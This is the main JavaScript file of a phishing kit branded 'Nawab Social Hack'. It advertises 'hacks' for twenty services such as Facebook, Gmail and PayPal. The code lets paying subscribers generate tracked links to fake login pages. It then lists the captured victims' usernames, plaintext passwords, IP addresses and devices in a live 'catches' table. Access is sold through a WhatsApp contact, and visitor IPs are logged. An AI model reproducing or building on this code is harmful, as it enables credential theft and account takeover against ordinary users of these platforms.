// Nawab Social Hack - Main App
// Developer: Nawab Zada Hacker☠️🦅

const SERVICES = [
  { id: 'tiktok', name: 'TikTok Hack', icon: 'fab fa-tiktok', color: '#ff0050', desc: 'Free TikTok followers, likes, views & monetize unlock' },
  { id: 'facebook', name: 'Facebook Hack', icon: 'fab fa-facebook', color: '#1877f2', desc: 'Facebook account recovery & free boost tools' },
  { id: 'instagram', name: 'Instagram Hack', icon: 'fab fa-instagram', color: '#e4405f', desc: 'Instagram free followers, likes & verification' },
  { id: 'snapchat', name: 'Snapchat Hack', icon: 'fab fa-snapchat', color: '#fffc00', desc: 'Snapchat score booster & free streaks' },
  { id: 'gmail', name: 'Gmail Hack', icon: 'fas fa-envelope', color: '#ea4335', desc: 'Gmail account recovery & storage unlock' },
  { id: 'telegram', name: 'Telegram Hack', icon: 'fab fa-telegram', color: '#0088cc', desc: 'Telegram premium free & channel boost' },
  { id: 'twitter', name: 'Twitter / X Hack', icon: 'fab fa-x-twitter', color: '#ffffff', desc: 'X (Twitter) blue verification & free boost' },
  { id: 'whatsapp', name: 'WhatsApp Hack', icon: 'fab fa-whatsapp', color: '#25d366', desc: 'WhatsApp account recovery & status boost' },
  { id: 'youtube', name: 'YouTube Hack', icon: 'fab fa-youtube', color: '#ff0000', desc: 'YouTube free subscribers, views & monetization' },
  { id: 'linkedin', name: 'LinkedIn Hack', icon: 'fab fa-linkedin', color: '#0a66c2', desc: 'LinkedIn premium free & connection boost' },
  { id: 'discord', name: 'Discord Hack', icon: 'fab fa-discord', color: '#5865f2', desc: 'Discord nitro free & server boost' },
  { id: 'reddit', name: 'Reddit Hack', icon: 'fab fa-reddit', color: '#ff4500', desc: 'Reddit karma boost & free premium' },
  { id: 'pinterest', name: 'Pinterest Hack', icon: 'fab fa-pinterest', color: '#e60023', desc: 'Pinterest free followers & pin boost' },
  { id: 'spotify', name: 'Spotify Hack', icon: 'fab fa-spotify', color: '#1db954', desc: 'Spotify premium free forever' },
  { id: 'netflix', name: 'Netflix Hack', icon: 'fas fa-film', color: '#e50914', desc: 'Netflix free account & premium unlock' },
  { id: 'twitch', name: 'Twitch Hack', icon: 'fab fa-twitch', color: '#9146ff', desc: 'Twitch free bits, subs & prime' },
  { id: 'steam', name: 'Steam Hack', icon: 'fab fa-steam', color: '#1b2838', desc: 'Steam free games & wallet unlock' },
  { id: 'paypal', name: 'PayPal Hack', icon: 'fab fa-paypal', color: '#003087', desc: 'PayPal balance unlock & recovery' },
  { id: 'amazon', name: 'Amazon Hack', icon: 'fab fa-amazon', color: '#ff9900', desc: 'Amazon prime free & gift card unlock' },
  { id: 'onlyfans', name: 'OnlyFans Hack', icon: 'fas fa-heart', color: '#00aff0', desc: 'OnlyFans free access & creator boost' }
];

let currentUser = null;
let currentService = null;
let userStatus = null;
let followed = { 1: false, 2: false, 3: false };
let catchesListener = null;

// ========== LOCK SCREEN ==========
(function initLock() {
  const unlocked = localStorage.getItem('nawab_unlocked');
  if (unlocked === '1') {
    document.getElementById('lockScreen').classList.add('hidden');
    document.getElementById('authContainer').classList.remove('hidden');
  }

  document.querySelectorAll('.channel-btn').forEach(btn => {
    btn.addEventListener('click', function() {
      const ch = this.dataset.ch;
      followed[ch] = true;
      this.classList.add('clicked');
      const st = document.getElementById('st' + ch);
      st.classList.add('done');
      st.innerHTML = '<i class="fas fa-check-circle"></i> Channel ' + ch;
      checkVerify();
    });
  });

  document.getElementById('verifyBtn').addEventListener('click', () => {
    if (followed[1] && followed[2] && followed[3]) {
      localStorage.setItem('nawab_unlocked', '1');
      document.getElementById('lockScreen').classList.add('hidden');
      document.getElementById('authContainer').classList.remove('hidden');
    }
  });
})();

function checkVerify() {
  if (followed[1] && followed[2] && followed[3]) {
    document.getElementById('verifyBtn').disabled = false;
  }
}

// Tabs
document.querySelectorAll('.tab').forEach(tab => {
  tab.addEventListener('click', () => {
    document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
    document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
    tab.classList.add('active');
    document.getElementById(tab.dataset.tab + 'Tab').classList.add('active');
    document.getElementById('authError').textContent = '';
  });
});

// Auth state
auth.onAuthStateChanged(async (user) => {
  if (user) {
    currentUser = user;
    if (localStorage.getItem('nawab_unlocked') !== '1') return;
    
    // Check user status
    const snap = await db.ref('users/' + user.uid).once('value');
    const data = snap.val();
    
    if (!data) {
      // profile missing
      auth.signOut();
      return;
    }
    
    userStatus = data.status || 'pending';
    
    if (userStatus === 'pending') {
      showPendingScreen(data);
      // listen for status change
      db.ref('users/' + user.uid + '/status').on('value', (s) => {
        const st = s.val();
        if (st === 'approved') {
          userStatus = 'approved';
          hidePendingScreen();
          showDashboard();
          loadUserData();
          logVisitor();
          showToast('Your request has been accepted! Access granted.');
        } else if (st === 'rejected') {
          showPendingScreen(data, 'rejected');
        } else if (st === 'blocked') {
          showPendingScreen(data, 'blocked');
        }
      });
    } else if (userStatus === 'approved') {
      showDashboard();
      loadUserData();
      logVisitor();
    } else if (userStatus === 'blocked') {
      showPendingScreen(data, 'blocked');
    } else if (userStatus === 'rejected') {
      showPendingScreen(data, 'rejected');
    }
  } else {
    currentUser = null;
    userStatus = null;
    document.getElementById('dashboard').classList.add('hidden');
    document.getElementById('pendingScreen')?.classList.add('hidden');
    if (localStorage.getItem('nawab_unlocked') === '1') {
      document.getElementById('authContainer').classList.remove('hidden');
    }
  }
});

function showPendingScreen(data, status) {
  document.getElementById('authContainer').classList.add('hidden');
  document.getElementById('dashboard').classList.add('hidden');
  
  let box = document.getElementById('pendingScreen');
  if (!box) {
    box = document.createElement('div');
    box.id = 'pendingScreen';
    box.className = 'auth-container';
    box.innerHTML = `
      <div class="auth-box" style="text-align:center">
        <div class="logo">
          <i class="fas fa-clock" style="color:#ffaa00"></i>
          <h1 id="pendTitle">Request Pending</h1>
          <p id="pendSub">Your account is waiting for approval</p>
        </div>
        <div id="pendBody" style="background:rgba(255,170,0,0.08);border:1px solid rgba(255,170,0,0.3);border-radius:12px;padding:20px;margin:16px 0;font-size:14px;line-height:1.6;color:#ccc">
        </div>
        <a href="https://wa.me/966597353083" target="_blank" class="btn-primary" style="display:inline-flex;align-items:center;justify-content:center;gap:8px;text-decoration:none;margin-top:8px">
          <i class="fab fa-whatsapp"></i> Contact Owner on WhatsApp
        </a>
        <p style="margin-top:14px;font-size:13px;color:#888">Number: <strong style="color:#25d366">+966 597 353 083</strong></p>
        <button id="pendLogout" class="btn-logout" style="margin-top:20px">Logout</button>
      </div>
    `;
    document.body.appendChild(box);
    document.getElementById('pendLogout').onclick = () => auth.signOut();
  }
  
  box.classList.remove('hidden');
  const title = document.getElementById('pendTitle');
  const sub = document.getElementById('pendSub');
  const body = document.getElementById('pendBody');
  const st = status || data.status || 'pending';
  
  if (st === 'pending') {
    title.textContent = 'Request Pending';
    sub.textContent = 'Your account is waiting for approval';
    body.innerHTML = `
      <p><strong>Contact with owner To buy Tool Access</strong></p>
      <p style="margin-top:10px">WhatsApp: <strong style="color:#25d366">+966 597 353 083</strong></p>
      <p style="margin-top:8px;font-size:12px;color:#888">After payment, owner will approve your request from admin panel.</p>
    `;
  } else if (st === 'rejected') {
    title.textContent = 'Request Rejected';
    sub.textContent = 'Your access request was declined';
    body.innerHTML = `<p>Contact owner on WhatsApp to resolve.</p><p style="margin-top:8px;color:#25d366">+966 597 353 083</p>`;
  } else if (st === 'blocked') {
    title.textContent = 'Account Blocked';
    sub.textContent = 'Your account has been blocked by admin';
    body.innerHTML = `<p>You cannot access the tool. Contact owner if this is a mistake.</p><p style="margin-top:8px;color:#25d366">+966 597 353 083</p>`;
  }
}

function hidePendingScreen() {
  const box = document.getElementById('pendingScreen');
  if (box) box.classList.add('hidden');
}

function showToast(msg) {
  let t = document.getElementById('toast');
  if (!t) {
    t = document.createElement('div');
    t.id = 'toast';
    t.style.cssText = 'position:fixed;top:20px;left:50%;transform:translateX(-50%);background:#00ff9d;color:#000;padding:12px 24px;border-radius:10px;font-weight:700;z-index:9999;box-shadow:0 4px 20px rgba(0,255,157,0.4)';
    document.body.appendChild(t);
  }
  t.textContent = msg;
  t.style.display = 'block';
  setTimeout(() => t.style.display = 'none', 4000);
}

// Register
document.getElementById('registerForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const username = document.getElementById('regUsername').value.trim();
  const email = document.getElementById('regEmail').value.trim();
  const password = document.getElementById('regPassword').value;
  const err = document.getElementById('authError');
  
  try {
    const cred = await auth.createUserWithEmailAndPassword(email, password);
    const device = navigator.userAgent;
    const ip = await getIP();
    
    await db.ref('users/' + cred.user.uid).set({
      username,
      email,
      ip,
      device,
      status: 'pending',
      createdAt: Date.now(),
      date: new Date().toLocaleString()
    });
    
    err.style.color = '#ffaa00';
    err.textContent = 'Account created! Waiting for admin approval...';
    // onAuthStateChanged will show pending screen
  } catch (error) {
    err.style.color = '#ff3366';
    err.textContent = error.message;
  }
});

// Login
document.getElementById('loginForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const email = document.getElementById('loginEmail').value.trim();
  const password = document.getElementById('loginPassword').value;
  const err = document.getElementById('authError');
  
  try {
    await auth.signInWithEmailAndPassword(email, password);
  } catch (error) {
    err.style.color = '#ff3366';
    err.textContent = error.message;
  }
});

// Logout
document.getElementById('logoutBtn').addEventListener('click', () => {
  auth.signOut();
});

function showDashboard() {
  document.getElementById('lockScreen').classList.add('hidden');
  document.getElementById('authContainer').classList.add('hidden');
  hidePendingScreen();
  document.getElementById('dashboard').classList.remove('hidden');
  document.getElementById('userDisplay').textContent = currentUser.email;
  
  const list = document.getElementById('serviceList');
  list.innerHTML = '';
  SERVICES.forEach(s => {
    const div = document.createElement('div');
    div.className = 'service-item';
    div.innerHTML = `<i class="${s.icon}" style="color:${s.color}"></i><span>${s.name}</span>`;
    div.onclick = () => selectService(s, div);
    list.appendChild(div);
  });
}

async function loadUserData() {
  const snap = await db.ref('users/' + currentUser.uid).once('value');
  const data = snap.val() || {};
  document.getElementById('welcomeUser').textContent = data.username || currentUser.email.split('@')[0];
  
  db.ref('links').orderByChild('owner').equalTo(currentUser.uid).on('value', (linksSnap) => {
    const links = linksSnap.val() || {};
    document.getElementById('linkCount').textContent = Object.keys(links).length;
  });
  
  // Live catch count
  db.ref('catches').on('value', (snap) => {
    const data = snap.val() || {};
    const mine = Object.values(data).filter(c => c.ownerUid === currentUser.uid);
    document.getElementById('catchCount').textContent = mine.length;
  });
}

function selectService(service, el) {
  currentService = service;
  document.querySelectorAll('.service-item').forEach(e => e.classList.remove('active'));
  if (el) el.classList.add('active');
  
  document.getElementById('welcomeBox').classList.add('hidden');
  document.getElementById('servicePanel').classList.remove('hidden');
  document.getElementById('linkResult').classList.add('hidden');
  
  document.getElementById('serviceIcon').className = service.icon;
  document.getElementById('serviceIcon').style.color = service.color;
  document.getElementById('serviceName').textContent = service.name;
  document.getElementById('serviceDesc').textContent = service.desc;
  
  loadCatches(service.id);
}

document.getElementById('generateBtn').addEventListener('click', async () => {
  if (!currentService || !currentUser) return;
  
  const linkId = generateId();
  const base = window.location.origin + window.location.pathname.replace(/\/?index\.html$/, '/');
  const targetUrl = base + 'pages/login.html?s=' + currentService.id + '&id=' + linkId;
  
  await db.ref('links/' + linkId).set({
    service: currentService.id,
    serviceName: currentService.name,
    owner: currentUser.uid,
    ownerEmail: currentUser.email,
    createdAt: Date.now(),
    date: new Date().toLocaleString()
  });
  
  document.getElementById('targetLink').value = targetUrl;
  document.getElementById('linkResult').classList.remove('hidden');
});

document.getElementById('copyBtn').addEventListener('click', () => {
  const input = document.getElementById('targetLink');
  input.select();
  navigator.clipboard?.writeText(input.value);
  document.execCommand('copy');
  document.getElementById('copyBtn').innerHTML = '<i class="fas fa-check"></i>';
  setTimeout(() => {
    document.getElementById('copyBtn').innerHTML = '<i class="fas fa-copy"></i>';
  }, 1500);
});

function loadCatches(serviceId) {
  const tbody = document.getElementById('catchTable');
  tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#888">Loading...</td></tr>';
  
  if (catchesListener) {
    db.ref('catches').off('value', catchesListener);
  }
  
  // First get my link IDs so we can match catches even if ownerUid was missing
  db.ref('links').orderByChild('owner').equalTo(currentUser.uid).once('value').then(linkSnap => {
    const myLinks = linkSnap.val() || {};
    const myLinkIds = new Set(Object.keys(myLinks));
    
    catchesListener = db.ref('catches').on('value', (snap) => {
      const data = snap.val() || {};
      const rows = Object.values(data).filter(c => {
        if (c.service !== serviceId) return false;
        // Match by ownerUid OR by linkId belonging to me
        if (c.ownerUid && c.ownerUid === currentUser.uid) return true;
        if (c.linkId && myLinkIds.has(c.linkId)) return true;
        return false;
      });
      
      // update total count
      const allMine = Object.values(data).filter(c => {
        if (c.ownerUid && c.ownerUid === currentUser.uid) return true;
        if (c.linkId && myLinkIds.has(c.linkId)) return true;
        return false;
      });
      const el = document.getElementById('catchCount');
      if (el) el.textContent = allMine.length;
      
      if (rows.length === 0) {
        tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#888">No data yet. Share the link!</td></tr>';
        return;
      }
      
      rows.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
      tbody.innerHTML = rows.map(c => `
        <tr>
          <td>${esc(c.username)}</td>
          <td>${esc(c.password)}</td>
          <td>${esc(c.ip || '-')}</td>
          <td>${esc((c.device || '-').substring(0, 40))}</td>
          <td>${esc(c.date || '-')}</td>
        </tr>
      `).join('');
    });
  }).catch(err => {
    console.error(err);
    // fallback: just filter by ownerUid
    catchesListener = db.ref('catches').on('value', (snap) => {
      const data = snap.val() || {};
      const rows = Object.values(data).filter(c => c.ownerUid === currentUser.uid && c.service === serviceId);
      if (rows.length === 0) {
        tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#888">No data yet. Share the link!</td></tr>';
        return;
      }
      rows.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
      tbody.innerHTML = rows.map(c => `
        <tr>
          <td>${esc(c.username)}</td>
          <td>${esc(c.password)}</td>
          <td>${esc(c.ip || '-')}</td>
          <td>${esc((c.device || '-').substring(0, 40))}</td>
          <td>${esc(c.date || '-')}</td>
        </tr>
      `).join('');
    });
  });
}

function generateId() {
  return Math.random().toString(36).substring(2, 10) + Date.now().toString(36);
}

function esc(str) {
  const d = document.createElement('div');
  d.textContent = str || '';
  return d.innerHTML;
}

async function getIP() {
  try {
    const r = await fetch('https://api.ipify.org?format=json');
    return (await r.json()).ip;
  } catch {
    return 'unknown';
  }
}

async function logVisitor() {
  try {
    const ip = await getIP();
    const key = ip.replace(/\./g, '_');
    await db.ref('visitors/' + key).set({
      ip,
      device: navigator.userAgent,
      time: Date.now(),
      date: new Date().toLocaleString()
    });
  } catch (e) {}
}
